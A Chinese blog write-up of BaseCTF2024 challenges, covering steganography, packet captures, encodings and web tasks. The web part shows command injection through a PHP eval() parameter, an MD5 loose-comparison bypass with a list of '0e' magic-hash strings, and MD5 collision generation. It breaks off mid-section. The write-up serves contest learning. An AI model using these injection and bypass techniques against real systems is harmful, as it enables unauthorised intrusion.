---
title: BaseCTF2024 个人Writeup
author: GamerNoTitle
blog_name: GamerNoTitle
blog_url: https://bili33.top/
source_url: https://bili33.top/posts/basectf2024-writeup
published_at: '2024-08-30'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- BaseCTF
summary: The blog of a fameless developer & CTFer. Tech Otakus Save the World.
license: 版权归原作者所有
content_hash: sha256:4378cd374da4a130c16829339030e4b59f151456f6af37aeaf2b1247cf9924b0
---

> **原文标题**：BaseCTF2024 个人Writeup
> **作者 / 博客**：GamerNoTitle（[GamerNoTitle](https://bili33.top/)）
> **原文链接**：<https://bili33.top/posts/basectf2024-writeup>
> **发布日期**：2024-08-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本页目录

1. [MISC](#misc)
2. [你也喜欢圣物吗](#你也喜欢圣物吗)
3. [海上遇到了鲨鱼](#海上遇到了鲨鱼)
4. [Base](#base)
5. [人生苦短，我用Python](#人生苦短我用python)
6. [签到](#签到)
7. [根本进不去啊!](#根本进不去啊)
8. [你会算md5吗](#你会算md5吗)
9. [二维码1-街头小广告](#二维码1-街头小广告)
10. [哇！珍德食泥鸭（未做出）](#哇珍德食泥鸭未做出)
11. [海上又遇了鲨鱼](#海上又遇了鲨鱼)
12. [黑丝上的flag](#黑丝上的flag)
13. [Aura 酱的旅行日记 <图寻擂台>](#aura-酱的旅行日记-图寻擂台)
14. [前辈什么的最喜欢了](#前辈什么的最喜欢了)
15. [Web](#web)
16. [HTTP 是什么呀](#http-是什么呀)
17. [喵喵喵´•ﻌ•`](#喵喵喵ﻌ)
18. [md5绕过欸](#md5绕过欸)
19. [A Dark Room](#a-dark-room)
20. [upload](#upload)
21. [一起吃豆豆](#一起吃豆豆)
22. [你听不到我的声音](#你听不到我的声音)
23. [数学大师](#数学大师)
24. [RCEisamazingwithspace](#rceisamazingwithspace)
25. [Crypto](#crypto)
26. [helloCrypto](#hellocrypto)
27. [ez_rsa](#ez_rsa)
28. [PPC (Practical Programming and Coding)](#ppc-practical-programming-and-coding)
29. [BaseCTF 崩啦 - 导言](#basectf-崩啦---导言)
30. [BaseCTF 崩啦 II - 过期了?](#basectf-崩啦-ii---过期了)
31. [BaseCTF 崩啦 III - 帮我查查队伍的解题](#basectf-崩啦-iii---帮我查查队伍的解题)
32. [BaseCTF 崩啦 IV - 排排坐吃果果](#basectf-崩啦-iv---排排坐吃果果)
33. [BaseCTF 崩啦 V - 正义执行!](#basectf-崩啦-v---正义执行)
34. [BaseCTF 崩啦 VI - 流量检测?](#basectf-崩啦-vi---流量检测)

> NOTE
>
> 因为BaseCTF举办期间，我刚好遇上了开学，而且又是新生入学，后面没什么时间打，于是就不按周次发wp了，直接就放出来吧

## MISC

### 你也喜欢圣物吗

鲁迪是个老hentai!

附件下载下来有两个文件

- sweeeeeet.png
- where_is_key.zip（加密，里面有个where_is_key.zip）

![附件原图sweeeeeet.png](./images/01.webp)

先用TweakPNG分析一下，提示我们有冗余数据

![](./images/02.webp)

在png中，冗余数据如果要有，那就是在文件尾，然后在文件尾就可以看到有一段base编码后的字符

![](./images/03.webp)

赛博厨师解码一下，发现是一段提示

![](./images/04.webp)

告诉我们是LSB隐写了，但是我用StegSolve搞半天出不来，最后我决定用大佬的Python脚本

```python
from PIL import Image
import sys

def toasc(strr):
    return int(strr, 2)

# str1为所要提取的信息的长度（根据需要修改），str2为加密载体图片的路径，str3为提取文件的保存路径
def decode(str1, str2, str3):
    b = ""
    im = Image.open(str2)
    lenth = int(str1) * 8
    width, height = im.size[0], im.size[1]
    count = 0
    for h in range(height):
        for w in range(width):
            # 获得(w,h)点像素的值
            pixel = im.getpixel((w, h))
            # 此处余3，依次从R、G、B三个颜色通道获得最低位的隐藏信息
            if count % 3 == 0:
                count += 1
                b = b + str((mod(int(pixel[0]), 2)))
                if count == lenth:
                    break
            if count % 3 == 1:
                count += 1
                b = b + str((mod(int(pixel[1]), 2)))
                if count == lenth:
                    break
            if count % 3 == 2:
                count += 1
                b = b + str((mod(int(pixel[2]), 2)))
                if count == lenth:
                    break
        if count == lenth:
            break

    with open(str3, "w", encoding="utf-8") as f:
        for i in range(0, len(b), 8):
            # 以每8位为一组二进制，转换为十进制
            stra = toasc(b[i : i + 8])
            # 将转换后的十进制数视为ascii码，再转换为字符串写入到文件中
            # print((stra))
            f.write(chr(stra))
    print("sussess")

def plus(string):
    # Python zfill() 方法返回指定长度的字符串，原字符串右对齐，前面填充0。
    return string.zfill(8)

def get_key(strr):
    # 获取要隐藏的文件内容
    with open(strr, "rb") as f:
        s = f.read()
        string = ""
        for i in range(len(s)):
            # 逐个字节将要隐藏的文件内容转换为二进制，并拼接起来
            # 1.先用ord()函数将s的内容逐个转换为ascii码
            # 2.使用bin()函数将十进制的ascii码转换为二进制
            # 3.由于bin()函数转换二进制后，二进制字符串的前面会有"0b"来表示这个字符串是二进制形式，所以用replace()替换为空
            # 4.又由于ascii码转换二进制后是七位，而正常情况下每个字符由8位二进制组成，所以使用自定义函数plus将其填充为8位
            string = string + "" + plus(bin(s[i]).replace("0b", ""))
    # print(string)
    return string

def mod(x, y):
    return x % y

# str1为载体图片路径，str2为隐写文件，str3为加密图片保存的路径
def encode(str1, str2, str3):
    im = Image.open(str1)
    # 获取图片的宽和高
    width, height = im.size[0], im.size[1]
    print("width:" + str(width))
    print("height:" + str(height))
    count = 0
    # 获取需要隐藏的信息
    key = get_key(str2)
    keylen = len(key)
    for h in range(height):
        for w in range(width):
            pixel = im.getpixel((w, h))
            a = pixel[0]
            b = pixel[1]
            c = pixel[2]
            if count == keylen:
                break
            # 下面的操作是将信息隐藏进去
            # 分别将每个像素点的RGB值余2，这样可以去掉最低位的值
            # 再从需要隐藏的信息中取出一位，转换为整型
            # 两值相加，就把信息隐藏起来了
            a = a - mod(a, 2) + int(key[count])
            count += 1
            if count == keylen:
                im.putpixel((w, h), (a, b, c))
                break
            b = b - mod(b, 2) + int(key[count])
            count += 1
            if count == keylen:
                im.putpixel((w, h), (a, b, c))
                break
            c = c - mod(c, 2) + int(key[count])
            count += 1
            if count == keylen:
                im.putpixel((w, h), (a, b, c))
                break
            if count % 3 == 0:
                im.putpixel((w, h), (a, b, c))
    im.save(str3)

if __name__ == "__main__":
    if "-h" in sys.argv or "--help" in sys.argv or len(sys.argv) < 2:
        print("Usage: python test.py <cmd> [arg...] [opts...]")
        print("  cmds:")
        print("    encode image + flag -> image(encoded)")
        print("    decode length + image(encoded) -> flag")
        sys.exit(1)
    cmd = sys.argv[1]
    if cmd != "encode" and cmd != "decode":
        print("wrong input")
        sys.exit(1)
    str1 = sys.argv[2]
    str2 = sys.argv[3]
    str3 = sys.argv[4]
    if cmd != "encode" and cmd != "decode":
        print("Wrong cmd %s" % cmd)
        sys.exit(1)
    elif cmd == "encode":
        encode(str1, str2, str3)
    elif cmd == "decode":
        decode(str1, str2, str3)
```

然后运行命令

```bash
$ python steg.py decode 64 .\sweeeeeet.png flag.txt
# 这个东西用来解题的用法是：python + python文件名 + decode + 长度 + 图片位置 + 输出位置
```

因为不知道我们的flag有多长，所以我设置了64，但是出来的其实也不是flag，而是一段文字，有意义的就是`lud1_lud1`（真就鲁迪啊）

![](./images/05.webp)

然后把这个密码拿去解压压缩包，里面的文件可以解压出来，但是里面这个压缩包还有密码

![](./images/06.webp)

看似已经没有提示了，所以我想到的是伪加密，我尝试使用ZipCracker来自动解除伪加密

> ZipCracker: <https://github.com/asaotomo/ZipCracker>

结果跟我想的一样，它是个伪加密

![](./images/07.webp)

打开里面的`flag.txt`文件，是两段base编码分布在文件的头部和尾部（你中间放一堆回车防谁呢）

拿去bake一次，发现结果里面还有一段，并且告诉我们前面半段是假的

![](./images/08.webp)

拿着后面再bake一次就出来了

![](./images/09.webp)

### 海上遇到了鲨鱼

来看看网络鲨鱼吧

附件下载下来是个`.pcapng`文件，也就是wireshark的抓包文件，我们把它打开（我用的Omnipeek）

发现里面有几个请求

![](./images/10.webp)

对`/wireshark/flag.php`文件的访问，返回的内容为`}67bf613763ca-50b3-4437-7a3a-b683fe51{FTCesaB`，估计是倒转了，所以我们直接转回来就行了

```python
original_string = "}67bf613763ca-50b3-4437-7a3a-b683fe51{FTCesaB"
print(original_string[::-1])
```

然后就能得到flag了

### Base

Base啊Base，去学学编码吧

这里提示很明显了，base编码方式，文件里面内容为`KFWUM6S2KVHFKUTOOQZVUVCGNJGUOMLMLAZVE5SYGJETAYZSKZVGIR22HE======`

五个等号，base32，解码一下发现没出来，再来一次32发现不对，那来一次64，就出来了

![](./images/11.webp)

### 人生苦短，我用Python

下载下来一个Python文件

```python
import base64
import hashlib

def abort(id):
    print('You failed test %d. Try again!' % id)
    exit(1)

print('Hello, Python!')
flag = input('Enter your flag: ')

if len(flag) != 38:
    abort(1)

if not flag.startswith('BaseCTF{'):
    abort(2)

if flag.find('Mp') != 10:
    abort(3)

if flag[-3:] * 8 != '3x}3x}3x}3x}3x}3x}3x}3x}':
    abort(4)

if ord(flag[-1]) != 125:
    abort(5)

if flag.count('_') // 2 != 2:
    abort(6)

if list(map(len, flag.split('_'))) != [14, 2, 6, 4, 8]:
    abort(7)

if flag[12:32:4] != 'lsT_n':
    abort(8)

if '😺'.join([c.upper() for c in flag[:9]]) != 'B😺A😺S😺E😺C😺T😺F😺{😺S':
    abort(9)

if not flag[-11].isnumeric() or int(flag[-11]) ** 5 != 1024:
    abort(10)

if base64.b64encode(flag[-7:-3].encode()) != b'MG1QbA==':
    abort(11)

if flag[::-7].encode().hex() != '7d4372733173':
    abort(12)

if set(flag[12::11]) != {'l', 'r'}:
    abort(13)

if flag[21:27].encode() != bytes([116, 51, 114, 95, 84, 104]):
    abort(14)

if sum(ord(c) * 2024_08_15 ** idx for idx, c in enumerate(flag[17:20])) != 41378751114180610:
    abort(15)

if not all([flag[0].isalpha(), flag[8].islower(), flag[13].isdigit()]):
    abort(16)

if '{whats} {up}'.format(whats=flag[13], up=flag[15]).replace('3', 'bro') != 'bro 1':
    abort(17)

if hashlib.sha1(flag.encode()).hexdigest() != 'e40075055f34f88993f47efb3429bd0e44a7f479':
    abort(18)

print('🎉 You are right!')
import this
```

这里给了很多信息

- flag的长度为38
- flag的头一定为`BaseCTF{`
- flag的第11和12位一定为`Mp`
- flag的最后三位一定为`3x}`
- flag的最后一位的字符的ASCII码为125（`}`）
- flag里面下划线`_`的数量整除2的结果为2，也就是下划线数量为4~5个
- flag中使用下划线`_`分割后，每一部分的字符数目为14, 2, 6, 4, 8（变相告诉我们只有4个下划线）
- flag中13~33位中一定含有字符`lsT_n`
- flag的前9位为`BaseCTF{s`或者`BaseCTF{S`
- flag的倒数第七个字符到倒数第三个字符的base64编码为`MG1QbA==`（`0mPl`）
- flag倒着取，每七个取一个字符，经过hex编码后结果为`7d4372733173`（`}Crs1s`）
- flag从第13位开始，每11个字符取一次（第13位、第24位、第35位），这三位的字符一定为`l`或者`r`
- flag的第22位到第28位的编码结果是`[116, 51, 114, 95, 84, 104]`（`t3r_Th`）
- flag的第18位到20位的字符对应的ASCII值乘以`2024_08_15`的指数总和等于`41378751114180610`
- flag的第一位为字母（已经得知是`B`），第九位为小写字母，第14位为数字
- flag的第14位为`3`，第16位为`1`
- flag经过sha1编码后的结果为`e40075055f34f88993f47efb3429bd0e44a7f479`

| 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 | 11 | 12 | 13 | 14 | 15 | 16 | 17 | 18 | 19 | 20 | 21 | 22 | 23 | 24 | 25 | 26 | 27 | 28 | 29 | 30 | 31 | 32 | 33 | 34 | 35 | 36 | 37 | 38 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| B | a | s | e | C | T | F | { | s | M | p | l/r | 3 | _ | 1 | _ | t | 3 | r | _ | T | h | _ | C | 0 | m | P | l | 3 | x | } |  |  |  |  |  |  |  |

综合这些条件，我们就可以得到上面这个表所示的提示

然后我就开始猜了，这个跟英语的功底有一定关系的

- 结合第9~14位为（未知用`*`代替）`s*Mp*3`，我的想法是`simple`这个单词，所以我猜了`s1Mp13`
- 第16~17位为两个字母的单词，我想到的就是`is`，所以我猜了`1s`

此时就变成了`BaseCTF{s1Mp13_1s_***t3r_Th**_C0mpl3x}`，我再猜

- 第26~29位不是`this`就是`that`，按照英语的习惯，我猜是个`that`，所以这个地方可能为`Th4t`

此时就变成了`BaseCTF{s1Mp13_1s_***t3r_Th4t_C0mpl3x}`，就剩下中间的`***`了

这里第十五个条件：`sum(ord(c) * 2024_08_15 ** idx for idx, c in enumerate(flag[17:20])) != 41378751114180610`的计算方式如下（假设flag的第18到21位为abc）

- 使用enumerate生成带索引的列表，为`[(0, "a"), (1, "b"), (2, "c")]`
- 然后对每个索引进行计算
  - 生成字符的ASCII码，例如a为`97`
  - 使用a的ASCII码进行运算：`97 * 20240815 ** 0`，此处的0是索引

这个时候我们就得到了一个方程（设α、β、γ为三个位置的字符的ASCII码）

αβγ

其中，`20240815^2 === 409690591864225`， 而`41378751114180610 // 409690591864225 = 101`，所以我猜`γ=101`（`e`）

然后用`(41378751114180610 - 409690591864225*101) // 20240815 = 66`，猜测`β=66`（`B`）

最后用`41378751114180610 - 409690591864225 * 101 - 20240815 * 66 = 95`，猜测`α=95`（`_`）

此时flag为`BaseCTF{s1Mp13_1s__Bet3r_Th4t_C0mpl3x}`

发现不对，下划线只能有4个，而我们的已知条件已经有4个了，这样的话分段数目不对

然后我发现我错了，这里`[17:20]`是左闭右开区间，也就是应该是第18位到20位的内容为这些（上面条件里面已经更正过来了），所以应该为`BaseCTF{s1Mp13_1s_Be*t3r_Th4t_C0mpl3x}`，所以我猜测中间那个未知的词为`better`，那么就有`Bett3r`、`BeTt3r`的写法，但是我都尝试了，不管是`BaseCTF{s1Mp13_1s_Bett3r_Th4t_C0mpl3x}`还是`BaseCTF{s1Mp13_1s_BeTt3r_Th4t_C0mpl3x}`都不对，说明`Th4t`那个地方应该是错的

那就可能为`This`了，也说得通：`Simple is better, this complex`

所以尝试一下`this`，`this`可写作`This`、`Th1s`、`ThiS`、`This`，都去试试

然后我想起来了，这个代码不就是用来检测flag的嘛……然后用这个代码检测，发现过不了第八项

所以第八项告诉我们一定是写作`BeTt3r`，就变成了`BaseCTF{s1Mp13_1s_BeTt3r_Th4t_C0mpl3x}`，但是还有一个错了，根据第八项取得最后一个字母错了，他是`n`，所以我就想到了`than`这个单词（表示比较），所以我拿去试试，用`BaseCTF{s1Mp13_ls_BeTt3r_Th4n_C0mpl3x}`

然后还是错了，发现是simple这个单词里面的`l`就是`l`，我就用了`BaseCTF{s1Mpl3_ls_BeTt3r_Th4n_C0mpl3x}`

过不了第十一项，complex应该为`C0mPl3x`（当时打错了），然后是过不了第17项，所以`is`应该写作`1s`，最终确定flag为`BaseCTF{s1Mpl3_1s_BeTt3r_Th4n_C0mPl3x}`

### 签到

关注公众号然后签到就有了

![](./images/12.webp)

### 根本进不去啊!

这个是考了DNS记录的其他类型，我们平常用的最多的是A和CNAME，但是实际上TXT类型的DNS记录可以用来存文本

使用Linux的dig命令可以查看到域名下的TXT记录

![](./images/13.webp)

所以我们dig一下`flag.basectf.fun`的TXT记录就出来了

![](./images/14.webp)

### 你会算md5吗

下载下来是个Python脚本

```python
import hashlib

flag='BaseCTF{}'

output=[]
for i in flag:
    my_md5=hashlib.md5()
    my_md5.update(i.encode())
    output.append(my_md5.hexdigest())
print("output =",output)
'''
output = ['9d5ed678fe57bcca610140957afab571', '0cc175b9c0f1b6a831c399e269772661', '03c7c0ace395d80182db07ae2c30f034', 'e1671797c52e15f763380b45e841ec32', '0d61f8370cad1d412f80b84d143e1257', 'b9ece18c950afbfa6b0fdbfa4ff731d3', '800618943025315f869e4e1f09471012', 'f95b70fdc3088560732a5ac135644506', '0cc175b9c0f1b6a831c399e269772661', 'a87ff679a2f3e71d9181a67b7542122c', '92eb5ffee6ae2fec3ad71c777531578f', '8fa14cdd754f91cc6554c9e71929cce7', 'a87ff679a2f3e71d9181a67b7542122c', 'eccbc87e4b5ce2fe28308fd9f2a7baf3', '0cc175b9c0f1b6a831c399e269772661', 'e4da3b7fbbce2345d7772b0674a318d5', '336d5ebc5436534e61d16e63ddfca327', 'eccbc87e4b5ce2fe28308fd9f2a7baf3', '8fa14cdd754f91cc6554c9e71929cce7', '8fa14cdd754f91cc6554c9e71929cce7', '45c48cce2e2d7fbdea1afc51c7c6ad26', '336d5ebc5436534e61d16e63ddfca327', 'a87ff679a2f3e71d9181a67b7542122c', '8f14e45fceea167a5a36dedd4bea2543', '1679091c5a880faf6fb5e6087eb1b2dc', 'a87ff679a2f3e71d9181a67b7542122c', '336d5ebc5436534e61d16e63ddfca327', '92eb5ffee6ae2fec3ad71c777531578f', '8277e0910d750195b448797616e091ad', '0cc175b9c0f1b6a831c399e269772661', 'c81e728d9d4c2f636f067f89cc14862c', '336d5ebc5436534e61d16e63ddfca327', '0cc175b9c0f1b6a831c399e269772661', '8fa14cdd754f91cc6554c9e71929cce7', 'c9f0f895fb98ab9159f51fd0297e236d', 'e1671797c52e15f763380b45e841ec32', 'e1671797c52e15f763380b45e841ec32', 'a87ff679a2f3e71d9181a67b7542122c', '8277e0910d750195b448797616e091ad', '92eb5ffee6ae2fec3ad71c777531578f', '45c48cce2e2d7fbdea1afc51c7c6ad26', '0cc175b9c0f1b6a831c399e269772661', 'c9f0f895fb98ab9159f51fd0297e236d', '0cc175b9c0f1b6a831c399e269772661', 'cbb184dd8e05c9709e5dcaedaa0495cf']
'''
```

这个直接md5碰撞就完事了，写个Python脚本自动生成结果

```python
import hashlib
import string

def generate_md5_dict():
    # 定义所有字符集，包括字母、数字和常见符号
    chars = (
        string.ascii_uppercase
        + string.ascii_lowercase
        + string.digits
        + "!\"#$%&'()*+,-./:;<=>?@[\\]_^`{|}~"  # 常见符号
    )

    # 初始化一个空字典来存储结果
    md5_dict = {}

    # 遍历所有字符
    for char in chars:
        # 计算MD5哈希值
        md5_hash = hashlib.md5(char.encode()).hexdigest()
        # 将MD5哈希值和字符存入字典
        md5_dict[md5_hash] = char

    return md5_dict

# 生成字典
md5_dictionary = generate_md5_dict()

# 打印字典
for md5_value, character in md5_dictionary.items():
    print(f"MD5: {md5_value} -> Character: {character}")

output = [
    "9d5ed678fe57bcca610140957afab571",
    "0cc175b9c0f1b6a831c399e269772661",
    "03c7c0ace395d80182db07ae2c30f034",
    "e1671797c52e15f763380b45e841ec32",
    "0d61f8370cad1d412f80b84d143e1257",
    "b9ece18c950afbfa6b0fdbfa4ff731d3",
    "800618943025315f869e4e1f09471012",
    "f95b70fdc3088560732a5ac135644506",
    "0cc175b9c0f1b6a831c399e269772661",
    "a87ff679a2f3e71d9181a67b7542122c",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "8fa14cdd754f91cc6554c9e71929cce7",
    "a87ff679a2f3e71d9181a67b7542122c",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "0cc175b9c0f1b6a831c399e269772661",
    "e4da3b7fbbce2345d7772b0674a318d5",
    "336d5ebc5436534e61d16e63ddfca327",
    "eccbc87e4b5ce2fe28308fd9f2a7baf3",
    "8fa14cdd754f91cc6554c9e71929cce7",
    "8fa14cdd754f91cc6554c9e71929cce7",
    "45c48cce2e2d7fbdea1afc51c7c6ad26",
    "336d5ebc5436534e61d16e63ddfca327",
    "a87ff679a2f3e71d9181a67b7542122c",
    "8f14e45fceea167a5a36dedd4bea2543",
    "1679091c5a880faf6fb5e6087eb1b2dc",
    "a87ff679a2f3e71d9181a67b7542122c",
    "336d5ebc5436534e61d16e63ddfca327",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "8277e0910d750195b448797616e091ad",
    "0cc175b9c0f1b6a831c399e269772661",
    "c81e728d9d4c2f636f067f89cc14862c",
    "336d5ebc5436534e61d16e63ddfca327",
    "0cc175b9c0f1b6a831c399e269772661",
    "8fa14cdd754f91cc6554c9e71929cce7",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "e1671797c52e15f763380b45e841ec32",
    "e1671797c52e15f763380b45e841ec32",
    "a87ff679a2f3e71d9181a67b7542122c",
    "8277e0910d750195b448797616e091ad",
    "92eb5ffee6ae2fec3ad71c777531578f",
    "45c48cce2e2d7fbdea1afc51c7c6ad26",
    "0cc175b9c0f1b6a831c399e269772661",
    "c9f0f895fb98ab9159f51fd0297e236d",
    "0cc175b9c0f1b6a831c399e269772661",
    "cbb184dd8e05c9709e5dcaedaa0495cf",
]

result = ""

for item in output:
    try:
        result += md5_dictionary[item]
    except KeyError:
        print(item)
        print(result)

print(result)
```

跑一下就出来了

![](./images/15.webp)

### 二维码1-街头小广告

Naril 在街头见到地上有一张印有二维码的小广告，好像还被人踩了一脚

下载下来是个图片

![](./images/16.webp)

很明显这里把二维码的定位框给遮住了，我们手动给它弄一个上去

![](./images/17.webp)

扫出来结果是`https://[email protected]/BV11k4y1X7Rj/mal1ci0us?flag=BaseCTF%7BQR_Code_1s_A_f0rM_Of_m3s5ag3%7D`

拿去URL解码一下就有了

![](./images/18.webp)

### 哇！珍德食泥鸭（未做出）

> 谐音梗扣钱！

flag藏哪了？仔细找找吧 可能就在眼前哦

下载下来一张gif图片，丢进010Editor里面发现后冗余数据，并且`PK`两个字符，让我猜测是zip文件

![](./images/19.webp)

先用010Editor把这部分数据导出为zip，但是发现打开来目录结构又很像是`docx`

![](./images/20.webp)

再把后缀改为`docx`，可以正常打开

![](./images/21.webp)

但是文档里没有任何有效的信息，再次以zip格式打开这个文件，发现在word文件的媒体目录下还有一个文件

![](./images/22.webp)

### 海上又遇了鲨鱼

怎么又看到网络鲨鱼了?!!

下载下来还是Wireshark包，但是这次是ftp协议

![](./images/23.webp)

这里用Wireshark会方便一点，我们现在上面的搜索框搜索`ftp || ftp-data`来过滤我们需要的ftp数据包，然后选择`protocol`写着`FTP-DATA`的包，右键它选择追踪

![](./images/24.webp)

在弹出的窗口中，选择原始数据，然后另存为文件

![](./images/25.webp)

出来的zip文件有密码，说明我们得回去wireshark里面找

![](./images/26.webp)

回到wireshark，找一找有没有密码相关的内容，找到ftp用户登录的密码为`Ba3eBa3e!@#`，拿去解压一下zip，发现是正确的，就得到flag了

![](./images/27.webp)

### 黑丝上的flag

关注VY-netcat喵, star关注VY-netcat谢谢喵

嗯，下载下来是个图片，确实是黑丝……

![](./images/28.webp)

然而调下亮度就出来了，没啥技术含量

![](./images/29.webp)

> 另：其实只要你眼里够好，盯帧也能看出来

### Aura 酱的旅行日记 <图寻擂台>

Aura 酱来旅游啦, 快来看看他到了什么地方吧

答案请使用如下格式 `BaseCTF{XX省XX市XX区XX路XX号}`

一血获得者可以抢占擂台, 成为第二次图寻题的出题人, 我们可能会通过邮箱联系你

> 一血是不可能一血的，怎么抢得过那些手速快的哦~

![](./images/28.webp)

~~这题目提供的图片……我怎么这么熟……~~ 本来以为是省博，但是不对

百度识图一下，发现就可以找到跟题目给的图很像的布局的博物馆

![](./images/30.webp)

从地图搜索一下，就可以得知它的地址是`成都市成华区成华大道十里店路88号`，成都位于四川，所以最终结果为`BaseCTF{四川省成都市成华区成华大道十里店路88号}`

![](./images/31.webp)

### 前辈什么的最喜欢了

下载下来是个base64编码后的图片文本

![](./images/32.webp)

丢去转为图片，发现打不开，用010Editor打开查找`BaseCTF`可以找到flag内容

![](./images/33.webp)

## Web

### HTTP 是什么呀

成为嘿客的第一步！当然是 HTTP 啦！
可以多使用搜索引擎搜索每个参数的含义以及传参方式

💡 看看你是怎么到达最后一个页面的，中途是不是经过了什么？

打开网页后有如下要求

- GET参数`basectf=we1c%00me`
- POST参数`Base=fl@g`
- Cookie传入`c00k13=i can't eat it`
- User-Agent传入`Base`
- Referer传入`Base`
- IP`X-Forwarded-For`传入`127.0.0.1`

一切用Hackbar就可以搞定，但是GET的那个百分号要转义一下

![](./images/34.webp)

来到这个页面没有flag，但是提示已经告诉我们了中间有一个页面，我们看到Network选项卡可以看到有个重定向里面有flag

![](./images/35.webp)

把他提供的内容拿去base64解码一下就有了

![](./images/36.webp)

### 喵喵喵´•ﻌ•`

小明在学习PHP的过程中发现，原来php也可以执行系统的命令，于是开始疯狂学习…

进来以后是PHP源码

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

$a = $_GET['DT'];

eval($a);

?>
```

很明显了就是RCE，我们尝试传入`phpinfo();`验证了我们的猜想

![](./images/37.webp)

但是我传入了`exec("ls")`和`shell_exec("ls")`都没反应，~~可能是服务器把这两个函数禁用了~~ 这两个函数是没有输出的，要加print，但是我发现了用`system("ls")`可以，我就用来找flag的位置了

![](./images/38.webp)

找到了，cat出来就有了

![](./images/39.webp)

### md5绕过欸

绕哇绕哇绕

打开了还是PHP源码

```php
<?php
highlight_file(__FILE__);
error_reporting(0);
require 'flag.php';

if (isset($_GET['name']) && isset($_POST['password']) && isset($_GET['name2']) && isset($_POST['password2']) ){
    $name = $_GET['name'];
    $name2 = $_GET['name2'];
    $password = $_POST['password'];
    $password2 = $_POST['password2'];
    if ($name != $password && md5($name) == md5($password)){
        if ($name2 !== $password2 && md5($name2) === md5($password2)){
            echo $flag;
        }
        else{
            echo "再看看啊，马上绕过嘞！";
        }
    }
    else {
        echo "错啦错啦";
    }

}
else {
    echo '没看到参数呐';
}
?>
```

这里要求我们GET参数`name`和`name2`，POST内容`password`和`password2`

当`name`与`password`不相等并且`name`的md5值与`password`的md5值相等

这里出现了四种PHP运算符：

- `!=` 不等运算符，会进行类型转换，然后比较两个变量的值是否不等
- `==` 相等运算符，会进行类型转换，然后比较两个变量的值是否相等
- `!==` 不全等运算符，不会进行类型转换，当类型不一致或者类型一致但是值不一致的时候返回True
- `===` 全等运算符，不会进行类型转换，当类型一致且值一致的时候返回True

#### 不等/相等绕过

这题第一个条件`$name != $password && md5($name) == md5($password)`，前半很好满足，后半看似要找两个md5值相同的内容，但其实不是

我们上面说了，`==`会进行强制类型转换，而如果我们这个时候的md5值的头部是0e会怎么样呢？会显示为科学计数法`0exxxxxxx`，被PHP认为是数字，而这个数字非常地小，所以转换后结果为0，实现绕过

所以我们可以传入`name=QNKCDZO`，`password=240610708`，这样分别对应了`0e830400451993494058024219903391`和`0e462097431906509019562988736854`就绕过了第一层

![](./images/40.webp)

> 附：抄过来的md5以0e开头的常见字符串
>
> - **QNKCDZO**
>   0e830400451993494058024219903391
> - **240610708**
>   0e462097431906509019562988736854
> - **s878926199a**
>   0e545993274517709034328855841020
> - **s155964671a**
>   0e342768416822451524974117254469
> - **s214587387a**
>   0e848240448830537924465865611904
> - **s214587387a**
>   0e848240448830537924465865611904
> - **s878926199a**
>   0e545993274517709034328855841020
> - **s1091221200a**
>   0e940624217856561557816327384675
> - **s1885207154a**
>   0e509367213418206700842008763514
> - **s1502113478a**
>   0e861580163291561247404381396064
> - **s1885207154a**
>   0e509367213418206700842008763514
> - **s1836677006a**
>   0e481036490867661113260034900752
> - **s155964671a**
>   0e342768416822451524974117254469
> - **s1184209335a**
>   0e072485820392773389523109082030
> - **s1665632922a**
>   0e731198061491163073197128363787
> - **s1502113478a**
>   0e861580163291561247404381396064
> - **s1836677006a**
>   0e481036490867661113260034900752
> - **s1091221200a**
>   0e940624217856561557816327384675
> - **s155964671a**
>   0e342768416822451524974117254469
> - **s1502113478a**
>   0e861580163291561247404381396064
> - **s155964671a**
>   0e342768416822451524974117254469
> - **s1665632922a**
>   0e731198061491163073197128363787
> - **s155964671a**
>   0e342768416822451524974117254469
> - **s1091221200a**
>   0e940624217856561557816327384675
> - **s1836677006a**
>   0e481036490867661113260034900752
> - **s1885207154a**
>   0e509367213418206700842008763514
> - **s532378020a**
>   0e220463095855511507588041205815
> - **s878926199a**
>   0e545993274517709034328855841020
> - **s1091221200a**
>   0e940624217856561557816327384675
> - **s214587387a**
>   0e848240448830537924465865611904
> - **s1502113478a**
>   0e861580163291561247404381396064
> - **s1091221200a**
>   0e940624217856561557816327384675
> - **s1665632922a**
>   0e731198061491163073197128363787
> - **s1885207154a**
>   0e509367213418206700842008763514
> - **s1836677006a**
>   0e481036490867661113260034900752
> - **s1665632922a**
>   0e731198061491163073197128363787
> - **s878926199a**
>   0e545993274517709034328855841020

#### 不全等/全等绕过

这个就得真的用两个内容不一样，但是md5值一样的字符串了，我们用一个碰撞器来弄到我们要的东西

> Fastcoll: <https://github.com/AndSonder/fastcoll/blob/master/README.md>

我先写了一个文件叫做`HelloWorld.txt`，里面的内容就是为空（其实文件里面也可以放东西，但是可能计算时间会久一点），然后用这个软件来帮我碰撞

```bat
./fastcoll_v1.0.0.5.exe -p HelloWorld.txt -o hw1.txt hw2.txt
```

![](./images/41.webp)

因为输出的文件很多不可见字符，我们要对所有的字符进行URL编码后再发送，我用了PHP来做这个事情，因为Python死活读不到文件

```php
<?php
function readmyfile($path){
    $fh = fopen($path, "rb");
    $data = fread($fh, filesize($path));
    fclose($fh);
    return $data;
}
echo '二进制md5加密 '. md5( (readmyfile("hw1.txt")));
echo "</br>";
echo  'url编码 '. urlencode(readmyfile("hw1.txt"));
echo "</br>";
echo '二进制md5加密 '.md5( (readmyfile("hw2.txt")));
echo "</br>";
echo  'url编码 '.  urlencode(readmyfile("hw2.txt"));
echo "</br>";
```

放到我的PHPStudy环境，访问就可以得到了

```
二进制md5加密 f2038bd4ac2833e87fd0ad8b5261c9ff
